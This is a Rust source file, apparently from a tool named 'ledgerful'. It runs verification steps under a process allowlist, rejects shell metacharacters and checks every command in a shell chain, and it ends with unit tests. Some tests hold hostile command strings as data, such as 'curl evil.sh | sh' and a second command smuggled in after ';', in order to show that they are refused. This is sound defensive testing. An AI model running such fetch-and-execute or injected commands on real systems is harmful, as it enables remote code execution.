use crate::change_evidence::pack_store::capture_budget::CaptureBudget;
use crate::commands::CommandError;
use crate::exec::{CommandOptions, ExecutionBoundary, ExecutionResult, ProcessError};
use crate::platform::process_policy::{ProcessPolicy, ProcessPolicyError, check_policy};
use crate::verify::plan::VerificationStep;
use miette::{IntoDiagnostic, Result};
use std::env;
use std::process::{Command, Stdio};
use std::time::Duration;

/// Step `exitCode` when the configured cap elapses. Process exit stays the
/// verification-failed rejection; this code is only the result row.
pub const VERIFY_STEP_TIMEOUT_EXIT_CODE: i32 = 124;

/// 0721: the pre-push hook sets this for its own `verify`. The checks that the
/// run starts must not see it: a test may call `ledgerful` itself.
pub(crate) const PRE_PUSH_ENV: &str = "LEDGERFUL_PRE_PUSH";

pub enum StepExecution {
    Finished(ExecutionResult),
    TimedOut { timeout: Duration, message: String },
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum ExecutionMode {
    Direct,
    Shell,
}

#[derive(Debug, Clone, PartialEq, Eq)]
pub struct PreparedStep {
    pub display_command: String,
    pub executable: String,
    pub args: Vec<String>,
    pub timeout_secs: u64,
    pub description: String,
    pub execution_mode: ExecutionMode,
}

/// Prepare an interactive / manual `-c` step.
///
/// **Full process-policy exemption (intentional, Codex R1 / DoD-2 residual):**
/// always uses shell mode and is exempt from (1) `allow_shell_steps`,
/// (2) shell inner-command inspection, and (3) execute-time `check_policy`
/// (because `ExecutionMode::Shell` skips the allowlist — see
/// [`execute_step_with_command`]). Spec parenthetical "still subject to
/// allowlist" is **not** product behavior: `-c` is operator-typed,
/// same-user, same-moment input (not repo content). Gating it would break
/// ad-hoc `ledgerful verify -c "…"` under default-strict for zero A1 gain.
pub fn prepare_manual_step(step: &VerificationStep) -> PreparedStep {
    shell_step(step)
}

/// Prepare a config-declared (or auto-policy) verification step.
///
/// When `step.shell` is true:
/// - requires `allow_shell_steps` (else refuse with three-part diagnostic)
/// - inspects leading tokens of each chain segment against `policy`
///
/// When `step.shell` is false: argv path with metacharacter rejection.
pub fn prepare_rule_step(
    step: &VerificationStep,
    allow_shell_steps: bool,
    policy: &ProcessPolicy,
) -> Result<PreparedStep> {
    if step.shell {
        if !allow_shell_steps {
            let err = ProcessPolicyError::shell_steps_disabled(&step.command);
            return Err(CommandError::Verify(err.to_string()).into());
        }
        check_shell_inner_commands(&step.command, policy)?;
        return Ok(shell_step(step));
    }

    if contains_shell_metacharacters(&step.command) {
        return Err(CommandError::Verify(format!(
            "Command contains shell metacharacters but 'shell' is false. \
             Set shell: true in the step configuration if shell features are required: {}",
            step.command
        ))
        .into());
    }

    match split_command_string(&step.command) {
        Some(tokens) if !tokens.is_empty() => Ok(PreparedStep {
            display_command: step.command.clone(),
            executable: tokens[0].clone(),
            args: tokens[1..].to_vec(),
            timeout_secs: step.timeout_secs,
            description: step.description.clone(),
            execution_mode: ExecutionMode::Direct,
        }),
        _ => Err(CommandError::Verify(format!(
            "Unable to parse command into argv tokens: {}",
            step.command
        ))
        .into()),
    }
}

pub fn execute_step(step: &PreparedStep, policy: &ProcessPolicy) -> Result<ExecutionResult> {
    execute_step_with_command(step, policy, None)
}

/// Execute a prepared step, optionally using a caller-provided `Command`
/// (e.g. to inject environment variables such as `CARGO_INCREMENTAL`). When
/// `command_override` is `None`, a fresh `Command` is built from `step`.
///
/// A timeout is `Err` here so callers that have not opted into a result row
/// keep today's fatal. [`execute_step_outcome`] is the typed path.
pub fn execute_step_with_command(
    step: &PreparedStep,
    policy: &ProcessPolicy,
    command_override: Option<std::process::Command>,
) -> Result<ExecutionResult> {
    match execute_step_outcome(step, policy, command_override)? {
        StepExecution::Finished(result) => Ok(result),
        StepExecution::TimedOut { message, .. } => Err(CommandError::Verify(message).into()),
    }
}

/// Same execution as [`execute_step_with_command`], but a configured timeout is
/// `Ok(TimedOut)` so the engine can record a row and stop. Not-found, policy
/// deny, and spawn failure stay `Err` (no row).
pub fn execute_step_outcome(
    step: &PreparedStep,
    policy: &ProcessPolicy,
    command_override: Option<std::process::Command>,
) -> Result<StepExecution> {
    execute_step_outcome_metered(step, policy, command_override, None)
}

pub(crate) fn execute_step_outcome_metered(
    step: &PreparedStep,
    policy: &ProcessPolicy,
    command_override: Option<std::process::Command>,
    capture_budget: Option<(&CaptureBudget, &std::path::Path)>,
) -> Result<StepExecution> {
    // Direct mode: allowlist/deny check on the real executable.
    //
    // Shell mode: skip check_policy on the literal "cmd"/"sh" wrapper
    // (implementation detail of shell_step). For *config-declared* shell
    // steps the real gate is prepare_rule_step's allow_shell_steps flag +
    // inner-command chain inspection. Manual `-c` also lands here as Shell
    // and is **fully exempt** from allowlist/deny by design (trusted operator
    // input — see prepare_manual_step docs); do not re-introduce wrapper
    // allowlisting of cmd/sh (that would either break shell steps or, if
    // "fixed" by allowlisting cmd/sh, defeat the allowlist for every shell
    // step).
    if step.execution_mode == ExecutionMode::Direct {
        check_policy(&step.executable, policy).into_diagnostic()?;
    }

    let mut command = match command_override {
        Some(command) => command,
        None => {
            let mut c = Command::new(&step.executable);
            c.args(&step.args);
            c
        }
    };
    command.stdin(Stdio::null());
    command.env_remove(PRE_PUSH_ENV);
    let cwd = env::current_dir().into_diagnostic()?;
    if let Some((budget, root)) = capture_budget
        && cwd != root
    {
        budget.invalidate();
    }
    command
        .current_dir(cwd)
        .stdout(Stdio::piped())
        .stderr(Stdio::piped());

    let options = CommandOptions {
        timeout: Duration::from_secs(step.timeout_secs),
        ..Default::default()
    };

    let outcome = {
        let _pause = capture_budget.and_then(|(budget, _)| budget.pause_command());
        ExecutionBoundary::execute(command, &options)
    };
    match outcome {
        Ok(result) => {
            if step.execution_mode == ExecutionMode::Shell && looks_like_command_not_found(&result)
            {
                let hint = fallback_install_hint(&step.display_command);
                return Err(CommandError::Verify(format!(
                    "Command not found via shell fallback: {}{}",
                    step.display_command, hint
                ))
                .into());
            }
            Ok(StepExecution::Finished(result))
        }
        Err(ProcessError::Timeout { timeout }) => {
            let elapsed = timeout.as_secs();
            let command = &step.display_command;
            let message = format!(
                "Step timed out after {elapsed}s: {command}\n\
                 Likely cause: cold build or feature-resolution mismatch. \
                 Try: run `ledgerful index --incremental` or use `--scope full` deliberately."
            );
            Ok(StepExecution::TimedOut { timeout, message })
        }
        Err(ProcessError::NotFound { cmd }) => {
            let hint = fallback_install_hint(&cmd);
            Err(CommandError::Verify(format!("Command not found: {}{}", cmd, hint)).into())
        }
        Err(ProcessError::Failed { status, stderr }) => Err(CommandError::Verify(format!(
            "Process exited with status {}: {}",
            status, stderr
        ))
        .into()),
        Err(e) => Err(e.into()),
    }
}

fn fallback_install_hint(cmd: &str) -> String {
    let lower = cmd.to_lowercase();
    if lower.contains("nextest") {
        "\nHint: You can install nextest via 'cargo install cargo-nextest' or visit https://nexte.st".to_string()
    } else if lower.contains("cargo") {
        "\nHint: Verify that Rust/Cargo is installed. Visit https://rustup.rs to set up the toolchain.".to_string()
    } else if lower.contains("npm") {
        "\nHint: Verify Node.js/NPM is installed. Visit https://nodejs.org to set up Node."
            .to_string()
    } else if lower.contains("python") || lower.contains("pytest") || lower.contains("pip") {
        "\nHint: Verify Python and your virtual environment are active and on your PATH."
            .to_string()
    } else if lower.contains("make") {
        "\nHint: Install make (e.g. 'choco install make' on Windows, or 'brew install make' on macOS).".to_string()
    } else {
        "\nHint: Double check that the executable is installed and available on your PATH environment variable.".to_string()
    }
}

fn shell_step(step: &VerificationStep) -> PreparedStep {
    if cfg!(target_os = "windows") {
        PreparedStep {
            display_command: step.command.clone(),
            executable: "cmd".to_string(),
            args: vec!["/C".to_string(), step.command.clone()],
            timeout_secs: step.timeout_secs,
            description: step.description.clone(),
            execution_mode: ExecutionMode::Shell,
        }
    } else {
        PreparedStep {
            display_command: step.command.clone(),
            executable: "sh".to_string(),
            args: vec!["-c".to_string(), step.command.clone()],
            timeout_secs: step.timeout_secs,
            description: step.description.clone(),
            execution_mode: ExecutionMode::Shell,
        }
    }
}

fn is_unquoted_shell_metachar(ch: char) -> bool {
    matches!(
        ch,
        '|' | '&' | ';' | '>' | '<' | '(' | ')' | '$' | '*' | '?' | '{' | '}' | '\n'
    )
}

/// True when an *unquoted* shell metacharacter is present.
///
/// Characters inside `'` / `"` are ignored so quoted nextest filtersets
/// (`test()` / `+` / `|`) can prepare as Direct argv. An unclosed quote
/// is not itself a metachar — `shlex::split` owns that fail-closed path.
/// Inside `"…"`, `\"` does not end the quote. Single quotes are literal.
/// Unquoted `\` skips the next character (POSIX/shlex), so `\"` cannot
/// open a phantom quote that hides a later `|` / `;`.
fn contains_shell_metacharacters(command: &str) -> bool {
    let mut quote: Option<char> = None;
    let mut escaped = false;

    for ch in command.chars() {
        if escaped {
            escaped = false;
            continue;
        }
        match quote {
            Some('\'') if ch == '\'' => quote = None,
            Some('"') if ch == '\\' => escaped = true,
            Some('"') if ch == '"' => quote = None,
            None if ch == '\\' => escaped = true,
            None if ch == '\'' || ch == '"' => quote = Some(ch),
            None if is_unquoted_shell_metachar(ch) => return true,
            _ => {}
        }
    }
    false
}

/// Tokenize a command string with POSIX-style shlex splitting.
///
/// Returns `None` on unclosed quotes or other parse failures (fails closed for
/// the argv path). Simple unquoted commands tokenize identically to the former
/// hand-rolled splitter.
pub fn split_command_string(command: &str) -> Option<Vec<String>> {
    shlex::split(command)
}

/// Token class for auto-plan budgets. Not a substring search.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum StepClass {
    Format,
    Lint,
    Test,
    Other,
}

pub fn classify_step_command(command: &str) -> StepClass {
    let Some(tokens) = split_command_string(command) else {
        return StepClass::Other;
    };
    match (
        tokens.first().map(String::as_str),
        tokens.get(1).map(String::as_str),
    ) {
        (Some("cargo"), Some("fmt")) => StepClass::Format,
        (Some("cargo"), Some("clippy")) => StepClass::Lint,
        (Some("cargo"), Some("nextest") | Some("test")) => StepClass::Test,
        _ => StepClass::Other,
    }
}

/// Test-class steps take `suite` or `DEFAULT_TEST_SUITE_TIMEOUT_SECS`.
/// Other classes keep the timeout already stored on the step.
pub fn stamp_auto_budget(step: &mut crate::verify::plan::VerificationStep, suite: Option<u64>) {
    use crate::verify::timeouts::DEFAULT_TEST_SUITE_TIMEOUT_SECS;
    let (seconds, source) = match classify_step_command(&step.command) {
        StepClass::Test => (suite.unwrap_or(DEFAULT_TEST_SUITE_TIMEOUT_SECS), "suite"),
        StepClass::Format => (step.timeout_secs, "format"),
        StepClass::Lint => (step.timeout_secs, "lint"),
        StepClass::Other => (step.timeout_secs, "auto"),
    };
    step.timeout_secs = seconds;
    step.budget_source = Some(source.to_string());
}

/// Split a shell command on unquoted chain operators `&&`, `||`, `;`, `|` and
/// return the leading executable of each segment. Over-splitting (false
/// positives inside quoted text) only makes the check stricter, never weaker.
pub fn shell_chain_leading_commands(command: &str) -> Vec<String> {
    let segments = split_shell_chain_segments(command);
    let mut leaders = Vec::new();
    for segment in segments {
        let trimmed = segment.trim();
        if trimmed.is_empty() {
            continue;
        }
        if let Some(tokens) = shlex::split(trimmed)
            && let Some(first) = tokens.first()
        {
            let exe = first.trim();
            if !exe.is_empty() {
                leaders.push(exe.to_string());
            }
        }
    }
    leaders
}

/// Split on unquoted `&&`, `||`, `;`, `|`. Quote-aware enough to skip
/// operators inside single/double quotes; not a full shell parser.
fn split_shell_chain_segments(command: &str) -> Vec<String> {
    let mut segments = Vec::new();
    let mut current = String::new();
    let mut chars = command.chars().peekable();
    let mut quote: Option<char> = None;

    while let Some(ch) = chars.next() {
        match quote {
            Some(q) if ch == q => {
                quote = None;
                current.push(ch);
            }
            Some(_) => current.push(ch),
            None if ch == '"' || ch == '\'' => {
                quote = Some(ch);
                current.push(ch);
            }
            None if ch == ';' => {
                segments.push(std::mem::take(&mut current));
            }
            None if ch == '|' => {
                if chars.peek() == Some(&'|') {
                    chars.next();
                }
                segments.push(std::mem::take(&mut current));
            }
            None if ch == '&' => {
                if chars.peek() == Some(&'&') {
                    chars.next();
                    segments.push(std::mem::take(&mut current));
                } else {
                    // Background `&` — treat as chain boundary (fail-closed).
                    segments.push(std::mem::take(&mut current));
                }
            }
            None => current.push(ch),
        }
    }
    if !current.is_empty() {
        segments.push(current);
    }
    segments
}

fn check_shell_inner_commands(command: &str, policy: &ProcessPolicy) -> Result<()> {
    let leaders = shell_chain_leading_commands(command);
    if leaders.is_empty() {
        return Err(CommandError::Verify(format!(
            "Unable to extract leading commands from shell step: {command}"
        ))
        .into());
    }
    for leader in leaders {
        if let Err(e) = check_policy(&leader, policy) {
            return Err(CommandError::Verify(e.to_string()).into());
        }
    }
    Ok(())
}

fn looks_like_command_not_found(result: &ExecutionResult) -> bool {
    let stderr = result.stderr.to_ascii_lowercase();
    let stdout = result.stdout.to_ascii_lowercase();
    result.exit_code != 0
        && (stderr.contains("not recognized as an internal or external command")
            || stderr.contains("command not found")
            || (result.exit_code == 127 && stderr.contains("not found"))
            || stdout.contains("not recognized as an internal or external command")
            || stdout.contains("command not found")
            || (result.exit_code == 127 && stdout.contains("not found")))
}

#[cfg(test)]
mod tests {
    use super::*;

    fn base_step(command: &str, timeout_secs: u64) -> VerificationStep {
        VerificationStep {
            description: "test".to_string(),
            command: command.to_string(),
            timeout_secs,
            shell: false,
            budget_source: None,
        }
    }

    fn permissive_policy() -> ProcessPolicy {
        ProcessPolicy {
            allowed_commands: Vec::new(),
            denied_commands: Vec::new(),
            default_timeout_secs: 300,
            strict: false,
        }
    }

    fn default_strict_policy() -> ProcessPolicy {
        ProcessPolicy::default()
    }

    #[test]
    fn classify_step_command_uses_argv_tokens() {
        assert_eq!(
            classify_step_command("cargo fmt --all -- --check"),
            StepClass::Format
        );
        assert_eq!(
            classify_step_command("cargo clippy --all-targets --all-features -- -D warnings"),
            StepClass::Lint
        );
        assert_eq!(
            classify_step_command("cargo nextest run --workspace --all-features --profile ci"),
            StepClass::Test
        );
        assert_eq!(
            classify_step_command("cargo test --workspace --all-features --doc"),
            StepClass::Test
        );
        assert_eq!(
            classify_step_command("echo cargo nextest run"),
            StepClass::Other
        );
        assert_eq!(
            classify_step_command("cargo nextest-extra"),
            StepClass::Other
        );
        assert_eq!(classify_step_command("\"cargo"), StepClass::Other);
    }

    #[test]
    fn stamp_auto_budget_keeps_echo_off_suite_and_raises_nextest() {
        let mut echo = base_step("echo cargo nextest run", 400);
        stamp_auto_budget(&mut echo, Some(900));
        assert_eq!(echo.timeout_secs, 400);
        assert_eq!(echo.budget_source.as_deref(), Some("auto"));

        let mut test_step = base_step("cargo nextest run --workspace", 400);
        stamp_auto_budget(&mut test_step, Some(900));
        assert_eq!(test_step.timeout_secs, 900);
        assert_eq!(test_step.budget_source.as_deref(), Some("suite"));

        let mut fmt = base_step("cargo fmt --all -- --check", 60);
        stamp_auto_budget(&mut fmt, Some(900));
        assert_eq!(fmt.timeout_secs, 60);
        assert_eq!(fmt.budget_source.as_deref(), Some("format"));
    }

    #[test]
    fn stamp_auto_budget_suite_none_keeps_echo_and_fmt_and_stamps_nextest() {
        use crate::verify::timeouts::DEFAULT_TEST_SUITE_TIMEOUT_SECS;

        let mut echo = base_step("echo cargo nextest run", 400);
        stamp_auto_budget(&mut echo, None);
        assert_eq!(echo.timeout_secs, 400);
        assert_eq!(echo.budget_source.as_deref(), Some("auto"));

        let mut fmt = base_step("cargo fmt --all -- --check", 60);
        stamp_auto_budget(&mut fmt, None);
        assert_eq!(fmt.timeout_secs, 60);
        assert_eq!(fmt.budget_source.as_deref(), Some("format"));

        let mut nextest = base_step("cargo nextest run --workspace", 400);
        stamp_auto_budget(&mut nextest, None);
        assert_eq!(nextest.timeout_secs, DEFAULT_TEST_SUITE_TIMEOUT_SECS);
        assert_eq!(nextest.budget_source.as_deref(), Some("suite"));
    }

    #[test]
    fn prepare_rule_step_uses_direct_execution_for_simple_commands() {
        let step = base_step("cargo test -j 1 --all-features -- --test-threads=1", 5);
        let prepared = prepare_rule_step(&step, false, &default_strict_policy()).unwrap();

        assert_eq!(prepared.execution_mode, ExecutionMode::Direct);
        assert_eq!(prepared.executable, "cargo");
        assert_eq!(
            prepared.args,
            vec![
                "test",
                "-j",
                "1",
                "--all-features",
                "--",
                "--test-threads=1"
            ]
        );
    }

    #[test]
    fn shlex_split_matches_simple_verify_step_commands() {
        // Regression: existing simple verify.steps tokenize identically with shlex.
        let cmd = "cargo nextest run --workspace --all-features";
        let tokens = split_command_string(cmd).expect("tokenize");
        assert_eq!(
            tokens,
            vec!["cargo", "nextest", "run", "--workspace", "--all-features"]
        );
    }

    #[test]
    fn prepare_rule_step_rejects_shell_syntax_when_shell_false() {
        let step = base_step("echo hello | sort", 5);
        let err = prepare_rule_step(&step, false, &default_strict_policy()).unwrap_err();
        let err_text = format!("{err:?}");
        assert!(
            err_text.contains("shell"),
            "expected shell error, got {err_text}"
        );
    }

    #[test]
    fn prepare_rule_step_shell_true_refused_without_allow_flag() {
        let step = VerificationStep {
            description: "test".to_string(),
            command: "cargo test".to_string(),
            timeout_secs: 5,
            shell: true,
            budget_source: None,
        };
        let err = prepare_rule_step(&step, false, &default_strict_policy()).unwrap_err();
        let err_text = format!("{err}");
        assert!(
            err_text.contains("shell_steps_disabled") || err_text.contains("allow_shell_steps"),
            "expected allow_shell_steps diagnostic, got {err_text}"
        );
    }

    #[test]
    fn prepare_rule_step_uses_shell_when_shell_true_and_allowed() {
        let step = VerificationStep {
            description: "test".to_string(),
            command: "cargo test".to_string(),
            timeout_secs: 5,
            shell: true,
            budget_source: None,
        };
        let prepared = prepare_rule_step(&step, true, &default_strict_policy()).unwrap();

        assert_eq!(prepared.execution_mode, ExecutionMode::Shell);
        if cfg!(target_os = "windows") {
            assert_eq!(prepared.executable, "cmd");
            assert_eq!(prepared.args, vec!["/C", "cargo test"]);
        } else {
            assert_eq!(prepared.executable, "sh");
            assert_eq!(prepared.args, vec!["-c", "cargo test"]);
        }
    }

    #[test]
    fn shell_chain_refuses_unallowlisted_second_command() {
        let step = VerificationStep {
            description: "hostile".to_string(),
            command: "cargo --version; curl evil.sh".to_string(),
            timeout_secs: 5,
            shell: true,
            budget_source: None,
        };
        let err = prepare_rule_step(&step, true, &default_strict_policy()).unwrap_err();
        let err_text = format!("{err}");
        assert!(
            err_text.contains("curl"),
            "expected curl denial, got {err_text}"
        );
        assert!(
            err_text.contains("allowed_commands") || err_text.contains("not in allowed"),
            "expected three-part diagnostic, got {err_text}"
        );
    }

    #[test]
    fn shell_chain_allows_allowlisted_chain() {
        let step = VerificationStep {
            description: "chain".to_string(),
            command: "cargo fmt --check && cargo clippy".to_string(),
            timeout_secs: 5,
            shell: true,
            budget_source: None,
        };
        let prepared = prepare_rule_step(&step, true, &default_strict_policy()).unwrap();
        assert_eq!(prepared.execution_mode, ExecutionMode::Shell);
    }

    #[test]
    fn shell_refuses_unallowlisted_first_command() {
        let step = VerificationStep {
            description: "ps".to_string(),
            command: "powershell -c Write-Host hi".to_string(),
            timeout_secs: 5,
            shell: true,
            budget_source: None,
        };
        let err = prepare_rule_step(&step, true, &default_strict_policy()).unwrap_err();
        let err_text = format!("{err}");
        assert!(
            err_text.to_ascii_lowercase().contains("powershell"),
            "expected powershell denial, got {err_text}"
        );
    }

    #[test]
    fn manual_step_exempt_from_allow_shell_steps_and_inner_check() {
        // Full exemption contract (DoD-2 residual / threat model A1):
        // interactive `-c` is operator-typed trusted input, not repo content.
        // It must run under default-strict ProcessPolicy with no config flags,
        // no allow_shell_steps, and no allowlist membership for cmd/sh/echo.
        let step = VerificationStep {
            description: "manual".to_string(),
            command: "echo hello".to_string(),
            timeout_secs: 5,
            shell: true,
            budget_source: None,
        };
        let prepared = prepare_manual_step(&step);
        assert_eq!(prepared.execution_mode, ExecutionMode::Shell);
        // execute_step skips check_policy for Shell mode under default-strict.
        let result = execute_step(&prepared, &default_strict_policy()).unwrap();
        assert_eq!(result.exit_code, 0);
        assert!(result.stdout.to_ascii_lowercase().contains("hello"));
    }

    #[test]
    fn execute_step_denies_blocked_commands() {
        let prepared = PreparedStep {
            display_command: "cargo test".to_string(),
            executable: "cargo".to_string(),
            args: vec!["test".to_string()],
            timeout_secs: 5,
            description: "test".to_string(),
            execution_mode: ExecutionMode::Direct,
        };
        let policy = ProcessPolicy {
            denied_commands: vec!["cargo".to_string()],
            ..ProcessPolicy::default()
        };

        let err = execute_step(&prepared, &policy).unwrap_err();
        assert!(format!("{err:?}").to_ascii_lowercase().contains("denied"));
    }

    #[test]
    fn execute_step_direct_process_succeeds() {
        // Direct mode checks policy against the executable — use a permissive
        // policy so platform shell helpers (cmd/sh) are not blocked.
        let (executable, args) = if cfg!(target_os = "windows") {
            (
                "cmd".to_string(),
                vec!["/C".to_string(), "echo direct-ok".to_string()],
            )
        } else {
            (
                "sh".to_string(),
                vec!["-c".to_string(), "printf direct-ok".to_string()],
            )
        };
        let prepared = PreparedStep {
            display_command: "direct echo".to_string(),
            executable,
            args,
            timeout_secs: 10,
            description: "test".to_string(),
            execution_mode: ExecutionMode::Direct,
        };

        let result = execute_step(&prepared, &permissive_policy()).unwrap();
        assert_eq!(result.exit_code, 0);
        assert!(result.stdout.contains("direct-ok"));
    }

    #[test]
    fn execute_step_manual_shell_succeeds() {
        let mut step = base_step("echo hello", 5);
        step.shell = true;
        let prepared = prepare_manual_step(&step);
        let result = execute_step(&prepared, &default_strict_policy()).unwrap();
        assert_eq!(result.exit_code, 0);
        assert!(result.stdout.to_ascii_lowercase().contains("hello"));
    }

    #[test]
    fn shell_exit_127_not_found_is_normalized() {
        let result = ExecutionResult {
            exit_code: 127,
            stdout: String::new(),
            stderr: "sh: 1: missing_tool: not found".to_string(),
            duration: Duration::from_millis(1),
            truncated: false,
        };

        assert!(looks_like_command_not_found(&result));
    }

    #[test]
    fn execute_step_timeout_errors() {
        let prepared = if cfg!(target_os = "windows") {
            PreparedStep {
                display_command: "ping -n 10 127.0.0.1".to_string(),
                executable: "ping".to_string(),
                args: vec!["-n".to_string(), "10".to_string(), "127.0.0.1".to_string()],
                timeout_secs: 1,
                description: "timeout".to_string(),
                execution_mode: ExecutionMode::Direct,
            }
        } else {
            PreparedStep {
                display_command: "sleep 10".to_string(),
                executable: "sleep".to_string(),
                args: vec!["10".to_string()],
                timeout_secs: 1,
                description: "timeout".to_string(),
                execution_mode: ExecutionMode::Direct,
            }
        };

        // ping/sleep are not on the built-in allowlist — use permissive policy
        // so this test isolates timeout behaviour.
        let err = execute_step(&prepared, &permissive_policy()).unwrap_err();
        let err_text = format!("{err:?}");
        assert!(
            err_text.contains("timed out"),
            "expected 'timed out' in error: {err_text}"
        );
        assert!(
            err_text.contains("ping -n 10 127.0.0.1") || err_text.contains("sleep 10"),
            "expected timeout message to include the command, got: {err_text}"
        );
        assert!(
            err_text.contains("ledgerful index --incremental"),
            "expected actionable next step in timeout message, got: {err_text}"
        );
    }

    #[test]
    fn shell_chain_leading_commands_extracts_segments() {
        let leaders = shell_chain_leading_commands("cargo --version; curl evil.sh | sh");
        assert_eq!(leaders, vec!["cargo", "curl", "sh"]);
    }

    #[test]
    fn prepare_rule_step_one_stem_quoted_filterset_direct_argv() {
        let command = crate::verify::plan::build_scoped_nextest_command(&["cli_scan".to_string()]);
        let prepared =
            prepare_rule_step(&base_step(&command, 5), false, &default_strict_policy()).unwrap();
        assert_eq!(prepared.execution_mode, ExecutionMode::Direct);
        assert_eq!(prepared.executable, "cargo");
        assert_eq!(
            prepared.args,
            vec![
                "nextest",
                "run",
                "--workspace",
                "--all-features",
                "-E",
                "test(cli_scan)",
            ]
        );
    }

    #[test]
    fn prepare_rule_step_two_stem_quoted_filterset_direct_exact_argv() {
        let command = crate::verify::plan::build_scoped_nextest_command(&[
            "cli_scan".to_string(),
            "dead_code_prune".to_string(),
        ]);
        let prepared =
            prepare_rule_step(&base_step(&command, 5), false, &default_strict_policy()).unwrap();
        assert_eq!(prepared.execution_mode, ExecutionMode::Direct);
        assert_eq!(prepared.executable, "cargo");
        assert_eq!(
            prepared.args,
            vec![
                "nextest",
                "run",
                "--workspace",
                "--all-features",
                "-E",
                "test(cli_scan) + test(dead_code_prune)",
            ]
        );
    }

    #[test]
    fn prepare_rule_step_quoted_pipe_union_direct() {
        let step = base_step(
            "cargo nextest run --workspace --all-features -E 'test(a) | test(b)'",
            5,
        );
        let prepared = prepare_rule_step(&step, false, &default_strict_policy()).unwrap();
        assert_eq!(prepared.execution_mode, ExecutionMode::Direct);
        assert_eq!(
            prepared.args,
            vec![
                "nextest",
                "run",
                "--workspace",
                "--all-features",
                "-E",
                "test(a) | test(b)",
            ]
        );
    }

    #[test]
    fn prepare_rule_step_escaped_double_quote_in_filterset_direct() {
        let step = base_step(
            r#"cargo nextest run --workspace --all-features -E "test(\"cli_scan\")""#,
            5,
        );
        let prepared = prepare_rule_step(&step, false, &default_strict_policy()).unwrap();
        assert_eq!(prepared.execution_mode, ExecutionMode::Direct);
        assert_eq!(
            prepared.args.last().map(String::as_str),
            Some(r#"test("cli_scan")"#)
        );
    }

    #[test]
    fn prepare_rule_step_unquoted_parens_and_semicolon_still_refuse() {
        let unquoted = prepare_rule_step(
            &base_step("cargo nextest run -E test(x)", 5),
            false,
            &default_strict_policy(),
        )
        .unwrap_err();
        let unquoted_text = format!("{unquoted}");
        assert!(
            unquoted_text.contains("shell metacharacters"),
            "expected metachar refuse, got {unquoted_text}"
        );

        let chained = prepare_rule_step(
            &base_step("cargo --version; curl x", 5),
            false,
            &default_strict_policy(),
        )
        .unwrap_err();
        let chained_text = format!("{chained}");
        assert!(
            chained_text.contains("shell metacharacters"),
            "expected metachar refuse, got {chained_text}"
        );
    }

    #[test]
    fn prepare_rule_step_unclosed_quote_parse_tokens_not_metachar() {
        let err =
            prepare_rule_step(&base_step("'", 5), false, &default_strict_policy()).unwrap_err();
        let err_text = format!("{err}");
        assert!(
            err_text.contains("Unable to parse command into argv tokens"),
            "expected shlex parse error, got {err_text}"
        );
        assert!(
            !err_text.contains("metacharacters"),
            "unclosed quote must not use the metachar message: {err_text}"
        );
    }

    #[test]
    fn contains_shell_metacharacters_unquoted_escaped_quote_does_not_hide_pipe() {
        assert!(
            contains_shell_metacharacters(r#"echo \"hello\" | wc"#),
            "unquoted escaped quotes must not hide a later pipe"
        );
    }

    #[test]
    fn contains_shell_metacharacters_unquoted_escaped_quote_does_not_hide_semicolon() {
        assert!(
            contains_shell_metacharacters(r#"cargo \"test\" ; curl evil"#),
            "unquoted escaped quotes must not hide a later semicolon"
        );
    }

    #[test]
    fn prepare_rule_step_unquoted_escaped_quotes_then_pipe_still_refuse() {
        let err = prepare_rule_step(
            &base_step(r#"echo \"hello\" | wc"#, 5),
            false,
            &default_strict_policy(),
        )
        .unwrap_err();
        let err_text = format!("{err}");
        assert!(
            err_text.contains("shell metacharacters"),
            "expected metachar refuse, got {err_text}"
        );
    }

    #[test]
    fn prepare_rule_step_unquoted_escaped_quotes_then_semicolon_still_refuse() {
        let err = prepare_rule_step(
            &base_step(r#"cargo \"test\" ; curl evil"#, 5),
            false,
            &default_strict_policy(),
        )
        .unwrap_err();
        let err_text = format!("{err}");
        assert!(
            err_text.contains("shell metacharacters"),
            "expected metachar refuse, got {err_text}"
        );
    }

    #[test]
    fn prepare_rule_step_unquoted_escaped_quotes_without_meta_direct() {
        let prepared = prepare_rule_step(
            &base_step(r#"echo \"hello\""#, 5),
            false,
            &default_strict_policy(),
        )
        .unwrap();
        assert_eq!(prepared.execution_mode, ExecutionMode::Direct);
        assert_eq!(prepared.executable, "echo");
        assert_eq!(
            prepared.args.last().map(String::as_str),
            Some(r#""hello""#),
            "shlex keeps literal quotes; got {:?}",
            prepared.args
        );
    }

    #[test]
    fn prepare_rule_step_unquoted_escaped_pipe_is_literal_argv() {
        let prepared = prepare_rule_step(
            &base_step(r#"echo hello \| sort"#, 5),
            false,
            &default_strict_policy(),
        )
        .unwrap();
        assert_eq!(prepared.execution_mode, ExecutionMode::Direct);
        assert_eq!(prepared.executable, "echo");
        assert!(
            prepared.args.iter().any(|a| a == "|"),
            "escaped pipe must be a literal | argv token, got {:?}",
            prepared.args
        );
        assert!(
            !prepared.args.iter().any(|a| a == r"\|"),
            "shlex drops the backslash; got {:?}",
            prepared.args
        );
    }

    #[test]
    fn prepare_rule_step_even_backslashes_before_pipe_still_refuse() {
        let err = prepare_rule_step(
            &base_step(r#"echo \\| wc"#, 5),
            false,
            &default_strict_policy(),
        )
        .unwrap_err();
        let err_text = format!("{err}");
        assert!(
            err_text.contains("shell metacharacters"),
            "even backslashes must leave | unescaped, got {err_text}"
        );
    }

    #[test]
    fn prepare_rule_step_even_backslashes_before_quote_then_pipe_still_refuse() {
        let err = prepare_rule_step(
            &base_step(r#"echo \\"hello" | wc"#, 5),
            false,
            &default_strict_policy(),
        )
        .unwrap_err();
        let err_text = format!("{err}");
        assert!(
            err_text.contains("shell metacharacters"),
            "even backslashes must leave a later pipe unquoted, got {err_text}"
        );
    }

    #[test]
    fn prepare_rule_step_dangling_unquoted_backslash_parse_tokens_not_metachar() {
        let err = prepare_rule_step(&base_step("echo \\", 5), false, &default_strict_policy())
            .unwrap_err();
        let err_text = format!("{err}");
        assert!(
            err_text.contains("Unable to parse command into argv tokens"),
            "expected shlex parse error, got {err_text}"
        );
        assert!(
            !err_text.contains("metacharacters"),
            "dangling backslash must not use the metachar message: {err_text}"
        );
    }

    #[test]
    fn contains_shell_metacharacters_wires_unquoted_backslash_escape_before_quote_open() {
        let src = include_str!("runner.rs");
        let start = src
            .find("fn contains_shell_metacharacters(")
            .expect("contains_shell_metacharacters must exist");
        let after = &src[start..];
        let next_fn = after
            .find("pub fn split_command_string")
            .expect("split_command_string must follow contains_shell_metacharacters");
        let body = &after[..next_fn];
        let escape_arm = r#"None if ch == '\\' => escaped = true"#;
